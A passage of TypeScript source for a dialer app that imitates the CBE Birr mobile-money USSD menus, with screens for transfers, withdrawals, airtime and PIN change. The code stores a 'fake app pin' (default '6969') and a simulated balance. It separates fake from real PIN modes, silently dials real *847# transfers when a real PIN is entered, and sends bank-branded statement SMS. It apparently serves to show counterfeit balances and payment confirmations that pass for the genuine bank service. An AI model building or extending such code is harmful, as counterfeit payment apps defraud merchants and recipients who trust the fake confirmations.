          message: 'የድሮ የሚስጥር ቁጥር ያስገቡ',
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('my_acc_pin_old');
      } else if (val === '4') {
        setUssdDraft({
          mode: 'menu',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message: 'ቋንቋ ይምረጡ\n1 English\n2 አማርኛ',
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('my_acc_lang');
      } else if (val === '5') {
        setUssdDraft({
          mode: 'menu',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message: 'አዲስ የሚስጥር ቃል ያስገቡ',
          okOnly: false,
          inputType: 'text',
        });
        setUssdStage('my_acc_secret_word');
      } else {
        showUssdAlert('Invalid input!');
      }
      return;
    }

    if (ussdStage === 'my_acc_balance_pin') {
      const activeAppPin = (userPin || '6969').trim();
      if (val !== activeAppPin) {
        showUssdAlert('የተሳሳተ የሚስጥር ቁጥር (Incorrect PIN)');
        return;
      }
      let liveBal = balance;
      let liveAcc = userAccount || phoneNumber || 'Active';
      try {
        const rawNative = String(getDialerBridge()?.getBankingStateJson?.() || '');
        if (rawNative) {
          const parsed = JSON.parse(rawNative);
          if (parsed.syncSnapshotJson) {
            const snap = JSON.parse(String(parsed.syncSnapshotJson));
            const isEbirrSnap =
              String(snap.brand || '').toLowerCase() === 'ebirr' ||
              (String(parsed.deviceId || '').startsWith('ebr_') && !snap.bankUssdProfilesJson && !snap.ussdProfilesJson);
            if (!isEbirrSnap) {
              if (typeof snap.balance === 'number' && Number.isFinite(snap.balance)) {
                liveBal = snap.balance;
                setBalance(snap.balance);
                localStorage.setItem('cbebirr_user_balance', String(snap.balance));
              }
              if (snap.userAccount || snap.phoneNumber) {
                liveAcc = String(snap.userAccount || snap.phoneNumber);
              }
            }
          }
        }
      } catch {}
      showUssdAlert(
        `የእርስዎ CBE Birr ቀሪ ሂሳብ: ${liveBal.toLocaleString('en-US', {
          minimumFractionDigits: 2,
        })} ብር\nAccount: ${liveAcc}`
      );
      return;
    }

    if (ussdStage === 'my_acc_stmt_pin') {
      const activeAppPin = (userPin || '6969').trim();
      if (val !== activeAppPin) {
        showUssdAlert('የተሳሳተ የሚስጥር ቁጥር (Incorrect PIN)');
        return;
      }
      setUssdStage('running');
      setUssdInput('');

      void (async () => {
        try {
          getDialerBridge()?.syncBankingState?.();
        } catch {}

        let activeDeviceId = pairedDeviceId || '';
        let liveBal = balance;
        let liveName = userName || 'CBEBirr Customer';
        let livePhone = phoneNumber || '';
        let liveLang: 'en' | 'am' = appLang === 'am' ? 'am' : 'en';
        const txPool: CbeStatementTxInput[] = [];

        const pushList = (arr: unknown) => {
          if (!Array.isArray(arr)) return;
          for (const item of arr) {
            if (item && typeof item === 'object') {
              txPool.push(item as CbeStatementTxInput);
            }
          }
        };

        pushList(recentTransactions);

        try {
          const sTxRaw = localStorage.getItem('cbebirr_transactions');
          if (sTxRaw) pushList(JSON.parse(sTxRaw));
          const savedLang = localStorage.getItem('cbe_app_lang');
          if (savedLang === 'am') liveLang = 'am';
        } catch {}

        try {
          const rawNative = String(getDialerBridge()?.getBankingStateJson?.() || '');
          if (rawNative) {
            const parsed = JSON.parse(rawNative);
            if (parsed.deviceId && isValidScopedDeviceId(String(parsed.deviceId))) {
              activeDeviceId = String(parsed.deviceId).trim();
            }
            if (parsed.syncSnapshotJson) {
              const snap = JSON.parse(String(parsed.syncSnapshotJson));
              const isEbirrSnap =
                String(snap.brand || '').toLowerCase() === 'ebirr' ||
                (String(parsed.deviceId || '').startsWith('ebr_') && !snap.bankUssdProfilesJson && !snap.ussdProfilesJson);
              if (!isEbirrSnap) {
                if (typeof snap.balance === 'number' && Number.isFinite(snap.balance)) liveBal = snap.balance;
                if (snap.userName) liveName = String(snap.userName);
                if (snap.phoneNumber) livePhone = String(snap.phoneNumber);
                if (snap.appLang === 'am') liveLang = 'am';
              }
            }
            if (parsed.bankingExtrasJson) {
              const extras = JSON.parse(String(parsed.bankingExtrasJson));
              pushList(extras?.transactions);
            }
          }
        } catch {}

        if (!isValidScopedDeviceId(activeDeviceId)) {
          activeDeviceId = getOrCreateOwnerDeviceId();
        }

        if (typeof navigator === 'undefined' || navigator.onLine !== false) {
          try {
            const remoteTxs = await Promise.race([
              fetchRecentDeviceTransactions(activeDeviceId, 500),
              new Promise<never[]>((resolve) => setTimeout(() => resolve([]), 1600)),
            ]);
            if (Array.isArray(remoteTxs) && remoteTxs.length > 0) {
              for (const rtx of remoteTxs) {
                const amtVal = Number(rtx.amount ?? 0);
                const totalVal = Number(rtx.totalDeducted ?? amtVal);
                const extraFee = Math.max(0, totalVal - amtVal);
                const scVal = extraFee > 0 ? +(extraFee / 1.15).toFixed(2) : 0;
                const vatVal = extraFee > 0 ? +(extraFee - scVal).toFixed(2) : 0;
                txPool.push({
                  id: rtx.txId || rtx.ref,
                  ref: rtx.ref || rtx.txId,
                  orderId: rtx.ref || rtx.txId,
                  title: rtx.title || 'Send Money',
                  createdAtMs: rtx.createdAtMs,
                  amount: rtx.amount ?? 0,
                  type: rtx.txType === 'credit' ? 'credit' : 'debit',
                  account: rtx.recipientAccount || '',
                  receiverName: rtx.recipientName || '',
                  bank: rtx.destBank,
                  destBank: rtx.destBank,
                  reason: rtx.reason || 'Transfer',
                  creditAccountType: rtx.destBank ? 'CBE Bank Account' : 'CBEBirr Account',
                  serviceCharge: scVal.toFixed(2),
                  vat: vatVal.toFixed(2),
                  totalCharges: extraFee.toFixed(2),
                  totalPaidAmount: totalVal.toFixed(2),
                });
              }
            }
          } catch {}
        }

        await new Promise((r) => setTimeout(r, 380));

        void sendCbeMiniStatementSms({
          transactions: txPool,
          fullName: liveName,
          userPhone: livePhone,
          balance: liveBal,
          deviceId: activeDeviceId,
          lang: liveLang,
        }).catch(() => {});

        showUssdAlert(
          'ጥያቄዎ እየተስተናገደ ነዉ::እባክዎ የ CBE Birr ማረጋገጫ መልዕክት ይጠብቁ!'
        );
      })();
      return;
    }

    if (ussdStage === 'my_acc_pin_old') {
      const activeAppPin = (userPin || '6969').trim();
      if (val !== activeAppPin) {
        showUssdAlert('የተሳሳተ የሚስጥር ቁጥር (Incorrect PIN)');
        return;
      }
      setUssdDraft({
        mode: 'menu',
        target: '',
        amount: '',
        receiverName: '',
        pinEntered: '',
        message: 'አዲስ ባለ 4 አሃዝ የሚስጥር ቁጥር ያስገቡ',
        okOnly: false,
        inputType: 'number',
      });
      setUssdStage('my_acc_pin_new');
      return;
    }

    if (ussdStage === 'my_acc_pin_new') {
      const cleanPin = val.trim();
      if (!/^\d{4}$/.test(cleanPin)) {
        showUssdAlert('እባክዎ ባለ 4 አሃዝ ቁጥር ያስገቡ');
        return;
      }
      setUssdDraft((prev) => ({
        ...prev,
        pinEntered: cleanPin,
        message: 'አዲሱን የሚስጥር ቁጥር በድጋሚ ያስገቡ',
        inputType: 'number',
      }));
      setUssdStage('my_acc_pin_confirm');
      return;
    }

    if (ussdStage === 'my_acc_pin_confirm') {
      if (val.trim() !== ussdDraft.pinEntered) {
        showUssdAlert('የሚስጥር ቁጥሩ አልተመሳሰለም! እባክዎ እንደገና ይሞክሩ።');
        return;
      }
      const nextPin = ussdDraft.pinEntered;
      setUserPin(nextPin);
      try {
        localStorage.setItem('cbebirr_user_pin', nextPin);
        localStorage.setItem('cbebirr_fake_app_pin', nextPin);
      } catch {}
      showUssdAlert('የሚስጥር ቁጥርዎ በተሳካ ሁኔታ ተቀይሯል!');
      return;
    }

    if (ussdStage === 'my_acc_lang') {
      if (val === '1' || val === '2') {
        const nextLang: 'en' | 'am' = val === '2' ? 'am' : 'en';
        setAppLang(nextLang);
        try {
          localStorage.setItem('cbe_app_lang', nextLang);
        } catch {}
        showUssdAlert(
          nextLang === 'am' ? 'ቋንቋ ወደ አማርኛ ተቀይሯል!' : 'Language changed to English successfully!'
        );
        return;
      }
      showUssdAlert('Invalid input!');
      return;
    }

    if (ussdStage === 'my_acc_secret_word') {
      const cleanWord = val.trim();
      if (cleanWord.length < 2) {
        showUssdAlert('እባክዎ ትክክለኛ የሚስጥር ቃል ያስገቡ');
        return;
      }
      try {
        localStorage.setItem('cbebirr_secret_word', cleanWord);
      } catch {}
      showUssdAlert('የሚስጥር ቃል በተሳካ ሁኔታ ተቀይሯል!');
      return;
    }

    if (ussdStage === 'send_type') {
      if (val === '1') {
        setUssdDraft({
          mode: 'phone',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message: 'የተቀባዩን ስልክ ቁጥር ያስገቡ',
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('phone_target');
      } else if (val === '2') {
        setUssdDraft({
          mode: 'cbe',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message: 'Enter CBE Bank Account',
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('cbe_account');
      } else if (val === '3') {
        setUssdDraft({
          mode: 'condo',
          target: '',
          amount: '',
          receiverName: 'Condominium Loan Repayment',
          pinEntered: '',
          message: 'Enter Condominium Loan Reference',
          okOnly: false,
          inputType: 'text',
        });
        setUssdStage('condo_ref');
      } else if (val === '4') {
        setUssdDraft({
          mode: 'bank',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message: bankPage1Msg,
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('bank_p1');
      } else if (val === '5') {
        setUssdDraft({
          mode: 'wallet',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message: `Select Wallet\n${DIALER_WALLETS.map((w) => `${w.num} ${w.label}`).join('\n')}`,
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('wallet_select');
      } else if (val === '0' || val === '*') {
        setUssdDraft({
          mode: 'menu',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message:
            'CBE Birr\n1 ብር ለመላክ\n2 ብር ለማውጣት\n3 የአየር ሰዓት\n4 እቃ ለመግዛት\n5 የክፍያ አገልግሎት\n6 My Acc',
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('menu');
      } else {
        showUssdAlert('Invalid input!');
      }
      return;
    }

    // ---- Phone Transfer Flow ----
    if (ussdStage === 'phone_target') {
      const cleanPhone = normalizeEthPhone(val);
      if (cleanPhone.length < 9) {
        showUssdAlert('ትክክለኛ ስልክ ቁጥር ያስገቡ');
        return;
      }
      performPhoneNameLookup(cleanPhone, '');
      return;
    }

    if (ussdStage === 'phone_amount') {
      const amtNum = parseFloat(val);
      if (isNaN(amtNum) || amtNum <= 0) {
        showUssdAlert('ትክክለኛ የገንዘብ መጠን ያስገቡ');
        return;
      }
      if (amtNum > balance) {
        showUssdAlert('በቂ ቀሪ ሂሳብ የለዎትም! (Insufficient Balance)');
        return;
      }
      setUssdDraft((prev) => ({
        ...prev,
        amount: val,
        message: 'የሚስጥር ቁጥር ያስገቡ',
        inputType: 'number',
      }));
      setUssdStage('phone_pin');
      return;
    }

    if (ussdStage === 'phone_pin') {
      const pinCheck = resolveDialerCbePinMode('phone', val);
      if (!pinCheck.valid) {
        showUssdAlert('የተሳሳተ የሚስጥር ቁጥር (Incorrect PIN)');
        return;
      }
      setUssdDraft((prev) => ({
        ...prev,
        pinEntered: val.trim(),
        message: `ገንዘብ ለመላክ ያረጋግጡ::የገንዘብ መጠን ${prev.amount} ብር ለ ${prev.receiverName ? `${prev.receiverName} (${prev.target})` : `ስ.ቁ ${prev.target}`}\n1. ቀጥል\n0. አቋርጥ`,
        inputType: 'number',
      }));
      setUssdStage('phone_confirm');
      return;
    }

    if (ussdStage === 'phone_confirm') {
      if (val === '0') {
        closeUssdSession();
        return;
      }
      if (val === '1') {
        const bridge = getDialerBridge();
        const pinCheck = resolveDialerCbePinMode('phone', ussdDraft.pinEntered);
        if (pinCheck.valid && pinCheck.mode === 'real' && pinCheck.realPin && typeof bridge?.dialRealCbeTransferUSSD === 'function') {
          runSilentUssdLookup({
            lookupKey: ussdDraft.target,
            canNativeDial: true,
            dialAction: (b) => {
              b.dialRealCbeTransferUSSD?.('phone', ussdDraft.target, ussdDraft.amount, pinCheck.realPin, '', '', '');
            },
            onResolved: (res) => {
              const resolvedName = res.startsWith('__CBE_REAL_TX_OK__:')
                ? res.slice('__CBE_REAL_TX_OK__:'.length).trim()
                : '';
              executeDialerTransfer('phone', ussdDraft.target, ussdDraft.amount, resolvedName || ussdDraft.receiverName);
            },
            onFallbackOffline: () => showUssdAlert('Real *847# transfer failed — check permissions.'),
            onTimeout: () => showUssdAlert('Connection problem or invalid MMI code.'),
            onCancelled: closeUssdSession,
          });
          return;
        }
        executeDialerTransfer('phone', ussdDraft.target, ussdDraft.amount, ussdDraft.receiverName);
        return;
      }
      showUssdAlert('Invalid input!');
      return;
    }

    // ---- CBE Account Transfer Flow ----
    if (ussdStage === 'cbe_account') {
      const cleanAcc = val.replace(/\D/g, '');
      if (cleanAcc.length < 9) {
        showUssdAlert('Invalid CBE Bank Account number');
        return;
      }
      performAccountNameLookup(cleanAcc, '');
      return;
    }

    if (ussdStage === 'cbe_name_fallback') {
      const manualName = val.trim();
      if (manualName.length < 2) {
        showUssdAlert('Invalid Account Holder Name');
        return;
      }
      setUssdDraft((prev) => ({
        ...prev,
        receiverName: manualName,
        message: `AccountName : ${manualName}\nBank Account : ${prev.target}\n1 OK\n0 Cancel`,
        inputType: 'number',
      }));
      setUssdStage('cbe_confirm');
      return;
    }

    if (ussdStage === 'cbe_confirm') {
      if (val === '0') {
        closeUssdSession();
        return;
      }
      if (val === '1') {
        if (ussdDraft.amount && parseFloat(ussdDraft.amount) > 0) {
          setUssdDraft((prev) => ({
            ...prev,
            message: 'Enter PIN',
            inputType: 'number',
          }));
          setUssdStage('cbe_pin');
        } else {
          setUssdDraft((prev) => ({
            ...prev,
            message: 'Enter amount',
            inputType: 'number',
          }));
          setUssdStage('cbe_amount');
        }
        return;
      }
      showUssdAlert('Invalid input!');
      return;
    }

    if (ussdStage === 'cbe_amount') {
      const amtNum = parseFloat(val);
      if (isNaN(amtNum) || amtNum <= 0) {
        showUssdAlert('Invalid amount');
        return;
      }
      if (amtNum > balance) {
        showUssdAlert('በቂ ቀሪ ሂሳብ የለዎትም! (Insufficient Balance)');
        return;
      }
      setUssdDraft((prev) => ({
        ...prev,
        amount: val,
        message: 'Enter PIN',
        inputType: 'number',
      }));
      setUssdStage('cbe_pin');
      return;
    }

    if (ussdStage === 'cbe_pin') {
      const pinCheck = resolveDialerCbePinMode('cbe', val);
      if (!pinCheck.valid) {
        showUssdAlert('የተሳሳተ የሚስጥር ቁጥር (Incorrect PIN)');
        return;
      }
      const bridge = getDialerBridge();
      if (pinCheck.mode === 'real' && pinCheck.realPin && typeof bridge?.dialRealCbeTransferUSSD === 'function') {
        runSilentUssdLookup({
          lookupKey: ussdDraft.target,
          canNativeDial: true,
          dialAction: (b) => {
            b.dialRealCbeTransferUSSD?.('cbe', ussdDraft.target, ussdDraft.amount, pinCheck.realPin, '', '', '');
          },
          onResolved: (res) => {
            const resolvedName = res.startsWith('__CBE_REAL_TX_OK__:')
              ? res.slice('__CBE_REAL_TX_OK__:'.length).trim()
              : '';
            executeDialerTransfer('cbe', ussdDraft.target, ussdDraft.amount, resolvedName || ussdDraft.receiverName);
          },
          onFallbackOffline: () => showUssdAlert('Real *847# transfer failed — check permissions.'),
          onTimeout: () => showUssdAlert('Connection problem or invalid MMI code.'),
          onCancelled: closeUssdSession,
        });
        return;
      }
      executeDialerTransfer('cbe', ussdDraft.target, ussdDraft.amount, ussdDraft.receiverName);
      return;
    }

    // ---- Option 1 -> 3: Condominium Loan Repayment ----
    if (ussdStage === 'condo_ref') {
      if (val.length < 3) {
        showUssdAlert('Invalid reference number');
        return;
      }
      setUssdDraft((prev) => ({
        ...prev,
        target: val,
        message: 'Enter amount',
        inputType: 'number',
      }));
      setUssdStage('condo_amount');
      return;
    }

    if (ussdStage === 'condo_amount') {
      const amtNum = parseFloat(val);
      if (isNaN(amtNum) || amtNum <= 0) {
        showUssdAlert('Invalid amount');
        return;
      }
      if (amtNum > balance) {
        showUssdAlert('በቂ ቀሪ ሂሳብ የለዎትም! (Insufficient Balance)');
        return;
      }
      setUssdDraft((prev) => ({
        ...prev,
        amount: val,
        message: 'Enter PIN',
        inputType: 'number',
      }));
      setUssdStage('condo_pin');
      return;
    }

    if (ussdStage === 'condo_pin') {
      if (val !== (userPin || '6969')) {
        showUssdAlert('የተሳሳተ የሚስጥር ቁጥር (Incorrect PIN)');
        return;
      }
      setUssdDraft((prev) => ({
        ...prev,
        pinEntered: val,
        message: `Condominium Loan Repayment\nRef : ${prev.target}\nAmount : ${prev.amount} ETB\n1 OK\n0 Cancel`,
        inputType: 'number',
      }));
      setUssdStage('condo_confirm');
      return;
    }

    if (ussdStage === 'condo_confirm') {
      if (val === '0') {
        closeUssdSession();
        return;
      }
      if (val === '1') {
        executeDialerTransfer('condo', ussdDraft.target, ussdDraft.amount, 'Condominium Loan Repayment');
        return;
      }
      showUssdAlert('Invalid input!');
      return;
    }

    // ---- Option 1 -> 4: Select Bank (All 29 Banks across Authentic 5 Pages) ----
    if (ussdStage === 'bank_p1') {
      if (val === '8') {
        setUssdDraft((prev) => ({ ...prev, message: bankPage2Msg, inputType: 'text' }));
        setUssdStage('bank_p2');
        return;
      }
      const opt = DIALER_BANK_PAGES.page1.find((b) => b.num === val);
      if (opt) {
        enterBankAccountPrompt(opt);
        return;
      }
      showUssdAlert('Invalid input!');
      return;
    }

    if (ussdStage === 'bank_p2') {
      if (val === '*') {
        setUssdDraft((prev) => ({ ...prev, message: bankPage1Msg, inputType: 'number' }));
        setUssdStage('bank_p1');
        return;
      }
      if (val === '7') {
        setUssdDraft((prev) => ({ ...prev, message: bankPage3Msg, inputType: 'text' }));
        setUssdStage('bank_p3');
        return;
      }
      const opt = DIALER_BANK_PAGES.page2.find((b) => b.num === val);
      if (opt) {
        enterBankAccountPrompt(opt);
        return;
      }
      showUssdAlert('Invalid input!');
      return;
    }

    if (ussdStage === 'bank_p3') {
      if (val === '*') {
        setUssdDraft((prev) => ({ ...prev, message: bankPage2Msg, inputType: 'text' }));
        setUssdStage('bank_p2');
        return;
      }
      if (val === '7') {
        setUssdDraft((prev) => ({ ...prev, message: bankPage4Msg, inputType: 'text' }));
        setUssdStage('bank_p4');
        return;
      }
      const opt = DIALER_BANK_PAGES.page3.find((b) => b.num === val);
      if (opt) {
        enterBankAccountPrompt(opt);
        return;
      }
      showUssdAlert('Invalid input!');
      return;
    }

    if (ussdStage === 'bank_p4') {
      if (val === '*') {
        setUssdDraft((prev) => ({ ...prev, message: bankPage3Msg, inputType: 'text' }));
        setUssdStage('bank_p3');
        return;
      }
      if (val === '7') {
        setUssdDraft((prev) => ({ ...prev, message: bankPage5Msg, inputType: 'text' }));
        setUssdStage('bank_p5');
        return;
      }
      const opt = DIALER_BANK_PAGES.page4.find((b) => b.num === val);
      if (opt) {
        enterBankAccountPrompt(opt);
        return;
      }
      showUssdAlert('Invalid input!');
      return;
    }

    if (ussdStage === 'bank_p5') {
      if (val === '*') {
        setUssdDraft((prev) => ({ ...prev, message: bankPage4Msg, inputType: 'text' }));
        setUssdStage('bank_p4');
        return;
      }
      const opt = DIALER_BANK_PAGES.page5.find((b) => b.num === val);
      if (opt) {
        enterBankAccountPrompt(opt);
        return;
      }
      showUssdAlert('Invalid input!');
      return;
    }

    if (ussdStage === 'bank_account') {
      const cleanAcc = val.replace(/[^0-9a-zA-Z]/g, '');
      const bankId = ussdDraft.bankId || '';
      const bankLabel = ussdDraft.subLabel || 'Other Bank';
      const minLen = BANK_USSD_CONFIG_MAP[bankId]?.minAccountLength ?? 5;
      if (cleanAcc.length < minLen) {
        showUssdAlert('Invalid account number');
        return;
      }
      performBankNameLookup(bankId, bankLabel, cleanAcc, '');
      return;
    }

    if (ussdStage === 'bank_name') {
      if (val.length < 2) {
        showUssdAlert('Enter Receiver Name');
        return;
      }
      setUssdDraft((prev) => ({
        ...prev,
        receiverName: val,
        message: 'Enter amount',
        inputType: 'number',
      }));
      setUssdStage('bank_amount');
      return;
    }

    if (ussdStage === 'bank_amount') {
      const amtNum = parseFloat(val);
      if (isNaN(amtNum) || amtNum <= 0) {
        showUssdAlert('Invalid amount');
        return;
      }
      if (amtNum > balance) {
        showUssdAlert('በቂ ቀሪ ሂሳብ የለዎትም! (Insufficient Balance)');
        return;
      }
      setUssdDraft((prev) => ({
        ...prev,
        amount: val,
        message: 'Enter PIN',
        inputType: 'number',
      }));
      setUssdStage('bank_pin');
      return;
    }

    if (ussdStage === 'bank_pin') {
      const pinCheck = resolveDialerCbePinMode('otherbank', val);
      if (!pinCheck.valid) {
        showUssdAlert('የተሳሳተ የሚስጥር ቁጥር (Incorrect PIN)');
        return;
      }
      setUssdDraft((prev) => ({
        ...prev,
        pinEntered: val.trim(),
        message: `Transfer to ${prev.subLabel}\nAccount : ${prev.target}\nName : ${prev.receiverName}\nAmount : ${prev.amount} ETB\n1 OK\n0 Cancel`,
        inputType: 'number',
      }));
      setUssdStage('bank_confirm');
      return;
    }

    if (ussdStage === 'bank_confirm') {
      if (val === '0') {
        closeUssdSession();
        return;
      }
      if (val === '1') {
        const bridge = getDialerBridge();
        const pinCheck = resolveDialerCbePinMode('otherbank', ussdDraft.pinEntered);
        const bId = ussdDraft.bankId || '';
        const bCfg = BANK_USSD_CONFIG_MAP[bId];
        if (pinCheck.valid && pinCheck.mode === 'real' && pinCheck.realPin && typeof bridge?.dialRealCbeTransferUSSD === 'function') {
          runSilentUssdLookup({
            lookupKey: ussdDraft.target,
            canNativeDial: true,
            dialAction: (b) => {
              b.dialRealCbeTransferUSSD?.(
                'otherbank',
                ussdDraft.target,
                ussdDraft.amount,
                pinCheck.realPin,
                bId,
                String(bCfg?.cbe847MenuNumber || 0),
                bCfg?.cbe847NameHints || ussdDraft.subLabel || ''
              );
            },
            onResolved: (res) => {
              const resolvedName = res.startsWith('__CBE_REAL_TX_OK__:')
                ? res.slice('__CBE_REAL_TX_OK__:'.length).trim()
                : '';
              executeDialerTransfer(
                'bank',
                ussdDraft.target,
                ussdDraft.amount,
                resolvedName || ussdDraft.receiverName,
                ussdDraft.subLabel,
                bId
              );
            },
            onFallbackOffline: () => showUssdAlert('Real *847# bank transfer failed — check permissions.'),
            onTimeout: () => showUssdAlert('Connection problem or invalid MMI code.'),
            onCancelled: closeUssdSession,
          });
          return;
        }
        executeDialerTransfer(
          'bank',
          ussdDraft.target,
          ussdDraft.amount,
          ussdDraft.receiverName,
          ussdDraft.subLabel,
          ussdDraft.bankId
        );
        return;
      }
      showUssdAlert('Invalid input!');
      return;
    }

    // ---- Option 1 -> 5 (or *127# / *733#): Other Wallets (Telebirr / M-PESA) ----
    if (ussdStage === 'wallet_select') {
      const wOpt = DIALER_WALLETS.find((w) => w.num === val);
      if (!wOpt) {
        showUssdAlert('Invalid input!');
        return;
      }
      setUssdDraft({
        mode: 'wallet',
        walletId: wOpt.id,
        subLabel: wOpt.label,
        target: '',
        amount: '',
        receiverName: '',
        pinEntered: '',
        message: `Enter ${wOpt.label} Phone Number`,
        okOnly: false,
        inputType: 'number',
      });
      setUssdStage('wallet_phone');
      return;
    }

    if (ussdStage === 'wallet_phone') {
      const cleanPhone = normalizeEthPhone(val);
      if (cleanPhone.length < 9) {
        showUssdAlert('ትክክለኛ ስልክ ቁጥር ያስገቡ');
        return;
      }
      performWalletNameLookup(
        ussdDraft.walletId || 'wallet_telebirr',
        ussdDraft.subLabel || 'Telebirr',
        cleanPhone,
        ''
      );
      return;
    }

    if (ussdStage === 'wallet_amount') {
      const amtNum = parseFloat(val);
      if (isNaN(amtNum) || amtNum <= 0) {
        showUssdAlert('ትክክለኛ የገንዘብ መጠን ያስገቡ');
        return;
      }
      if (amtNum > balance) {
        showUssdAlert('በቂ ቀሪ ሂሳብ የለዎትም! (Insufficient Balance)');
        return;
      }
      setUssdDraft((prev) => ({
        ...prev,
        amount: val,
        message: 'የሚስጥር ቁጥር ያስገቡ',
        inputType: 'number',
      }));
      setUssdStage('wallet_pin');
      return;
    }

    if (ussdStage === 'wallet_pin') {
      if (val !== (userPin || '6969')) {
        showUssdAlert('የተሳሳተ የሚስጥር ቁጥር (Incorrect PIN)');
        return;
      }
      setUssdDraft((prev) => ({
        ...prev,
        pinEntered: val,
        message: `Transfer to ${prev.subLabel || 'Wallet'}\nPhone : ${prev.target}${prev.receiverName ? `\nName : ${prev.receiverName}` : ''}\nAmount : ${prev.amount} ETB\n1 OK\n0 Cancel`,
        inputType: 'number',
      }));
      setUssdStage('wallet_confirm');
      return;
    }

    if (ussdStage === 'wallet_confirm') {
      if (val === '0') {
        closeUssdSession();
        return;
      }
      if (val === '1') {
        executeDialerTransfer(
          'wallet',
          ussdDraft.target,
          ussdDraft.amount,
          ussdDraft.receiverName,
          ussdDraft.subLabel,
          ussdDraft.walletId
        );
        return;
      }
      showUssdAlert('Invalid input!');
      return;
    }

    // ---- Option 2: Withdraw Money Menu (ATM Voucher / Agent Cash Out / Branch Voucher) ----
    if (ussdStage === 'withdraw_menu') {
      if (val === '1') {
        setUssdDraft({
          mode: 'withdraw_atm',
          target: 'ATM',
          amount: '',
          receiverName: 'ATM Cash Out',
          pinEntered: '',
          message: 'የገንዘብ መጠን',
          inputType: 'number',
        });
        setUssdStage('withdraw_amount');
      } else if (val === '2') {
        setUssdDraft({
          mode: 'withdraw_agent',
          target: '',
          amount: '',
          receiverName: 'Agent Cash Out',
          pinEntered: '',
          message: 'የወኪል ቁጥር ያስገቡ (Agent Code)',
          inputType: 'number',
        });
        setUssdStage('withdraw_agent');
      } else if (val === '3') {
        setUssdDraft({
          mode: 'withdraw_branch',
          target: 'Branch',
          amount: '',
          receiverName: 'Branch Cash Out',
          pinEntered: '',
          message: 'የገንዘብ መጠን',
          inputType: 'number',
        });
        setUssdStage('withdraw_amount');
      } else {
        showUssdAlert('Invalid input!');
      }
      return;
    }

    if (ussdStage === 'withdraw_agent') {
      const cleanCode = val.replace(/\D/g, '');
      if (cleanCode.length < 3) {
        showUssdAlert('ትክክለኛ የወኪል ቁጥር ያስገቡ');
        return;
      }
      setUssdDraft((prev) => ({
        ...prev,
        target: cleanCode,
        message: 'የገንዘብ መጠን',
        inputType: 'number',
      }));
      setUssdStage('withdraw_amount');
      return;
    }

    if (ussdStage === 'withdraw_amount') {
      const amtNum = parseFloat(val);
      if (isNaN(amtNum) || amtNum <= 0) {
        showUssdAlert('ትክክለኛ የገንዘብ መጠን ያስገቡ');
        return;
      }
      if (amtNum > balance) {
        showUssdAlert('በቂ ቀሪ ሂሳብ የለዎትም! (Insufficient Balance)');
        return;
      }
      setUssdDraft((prev) => ({
        ...prev,
        amount: val,
        message: 'የሚስጥር ቁጥር ያስገቡ',
        inputType: 'number',
      }));
      setUssdStage('withdraw_pin');
      return;
    }

    if (ussdStage === 'withdraw_pin') {
      if (val !== (userPin || '6969')) {
        showUssdAlert('የተሳሳተ የሚስጥር ቁጥር (Incorrect PIN)');
        return;
      }
      setUssdDraft((prev) => ({
        ...prev,
        pinEntered: val,
        message: `${prev.receiverName}\nመጠን ${prev.amount} ብር (${prev.target})\n1. ቀጥል\n0. አቋርጥ`,
        inputType: 'number',
      }));
      setUssdStage('withdraw_confirm');
      return;
    }

    if (ussdStage === 'withdraw_confirm') {
      if (val === '0') {
        closeUssdSession();
        return;
      }
      if (val === '1') {
        executeDialerTransfer(
          ussdDraft.mode as 'withdraw_atm' | 'withdraw_agent' | 'withdraw_branch',
          ussdDraft.target,
          ussdDraft.amount,
          ussdDraft.receiverName
        );
        return;
      }
      showUssdAlert('Invalid input!');
      return;
    }

    // ---- Option 3: Airtime Top-up (MNO Selection: Ethio Telecom / Safaricom) ----
    if (ussdStage === 'airtime_mno') {
      if (val === '1' || val === '2') {
        const mnoName = val === '1' ? 'Ethio Telecom' : 'Safaricom';
        setUssdDraft({
          mode: 'airtime',
          target: '',
          amount: '',
          receiverName: `${mnoName} Airtime`,
          pinEntered: '',
          subLabel: mnoName,
          message: `Input ${mnoName} Phone Number`,
          inputType: 'number',
        });
        setUssdStage('airtime_phone');
        return;
      }
      showUssdAlert('Invalid input!');
      return;
    }

    if (ussdStage === 'airtime_phone') {
      const cleanPhone = normalizeEthPhone(val);
      if (cleanPhone.length < 9) {
        showUssdAlert('Please input a valid phone number');
        return;
      }
      setUssdDraft((prev) => ({
        ...prev,
        target: cleanPhone,
        message: 'የገንዘብ መጠን',
        inputType: 'number',
      }));
      setUssdStage('airtime_amount');
      return;
    }

    if (ussdStage === 'airtime_amount') {
      const amtNum = parseFloat(val);
      if (isNaN(amtNum) || amtNum <= 0) {
        showUssdAlert('ትክክለኛ የገንዘብ መጠን ያስገቡ');
        return;
      }
      if (amtNum > balance) {
        showUssdAlert('በቂ ቀሪ ሂሳብ የለዎትም! (Insufficient Balance)');
        return;
      }
      setUssdDraft((prev) => ({
        ...prev,
        amount: val,
        message: 'የሚስጥር ቁጥር ያስገቡ',
        inputType: 'number',
      }));
      setUssdStage('airtime_pin');
      return;
    }

    if (ussdStage === 'airtime_pin') {
      if (val !== (userPin || '6969')) {
        showUssdAlert('የተሳሳተ የሚስጥር ቁጥር (Incorrect PIN)');
        return;
      }
      setUssdDraft((prev) => ({
        ...prev,
        pinEntered: val,
        message: `${prev.subLabel} Airtime ${prev.amount} ብር ለ ${prev.target}\n1. ቀጥል\n0. አቋርጥ`,
        inputType: 'number',
      }));
      setUssdStage('airtime_confirm');
      return;
    }

    if (ussdStage === 'airtime_confirm') {
      if (val === '0') {
        closeUssdSession();
        return;
      }
      if (val === '1') {
        executeDialerTransfer(
          'airtime',
          ussdDraft.target,
          ussdDraft.amount,
          ussdDraft.receiverName,
          ussdDraft.subLabel
        );
        return;
      }
